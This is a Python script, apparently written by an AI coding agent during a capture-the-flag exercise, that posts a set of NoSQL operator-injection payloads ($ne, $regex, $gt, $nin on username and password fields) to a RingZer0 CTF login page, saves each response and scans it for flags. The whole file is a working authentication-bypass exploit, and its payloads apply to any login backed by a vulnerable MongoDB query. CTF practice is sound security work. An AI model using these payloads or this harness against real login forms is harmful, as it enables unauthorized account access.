#!/usr/bin/env python3
import re
from pathlib import Path
from urllib.request import Request, urlopen

BASE = "http://challenges.ringzer0ctf.com:10309/"
OUT = Path(__file__).resolve().parent / "nosql_param_probe"
OUT.mkdir(exist_ok=True)

CASES = {
    "ne_blank": b"username%5B%24ne%5D=&password%5B%24ne%5D=",
    "regex_any": b"username%5B%24regex%5D=.&password%5B%24regex%5D=.",
    "gt_empty": b"username%5B%24gt%5D=&password%5B%24gt%5D=",
    "admin_ne": b"username=admin&password%5B%24ne%5D=x",
    "root_ne": b"username=root&password%5B%24ne%5D=x",
    "user_ne": b"username=user&password%5B%24ne%5D=x",
    "not_admin": b"username%5B%24nin%5D%5B%5D=admin&password%5B%24ne%5D=x",
    "regex_admin": b"username%5B%24regex%5D=^admin&password%5B%24ne%5D=x",
    "regex_nonempty_pass": b"username%5B%24regex%5D=.&password%5B%24regex%5D=.",
}

def textify(html: str) -> str:
    html = re.sub(r"(?is)<script.*?</script>|<style.*?</style>", " ", html)
    return re.sub(r"\s+", " ", re.sub(r"(?s)<[^>]+>", " ", html)).strip()

def post(raw: bytes):
    req = Request(
        BASE,
        data=raw,
        headers={
            "User-Agent": "codex-ctf-nosql-probe/1.0",
            "Content-Type": "application/x-www-form-urlencoded",
        },
    )
    with urlopen(req, timeout=15) as resp:
        body = resp.read().decode("utf-8", errors="replace")
        return resp.status, body

def main():
    for name, raw in CASES.items():
        try:
            status, body = post(raw)
        except Exception as exc:
            print(f"=== {name} === ERROR {exc}")
            continue
        (OUT / f"{name}.html").write_text(body, encoding="utf-8")
        text = textify(body)
        print(f"=== {name} === status={status} len={len(body)}")
        print(text[:1200])
        for flag in re.findall(r"FLAG-[A-Za-z0-9_{}@!#%:;.,+=/\\-]+", body):
            print(f"FLAG-HIT {flag}")

if __name__ == "__main__":
    main()
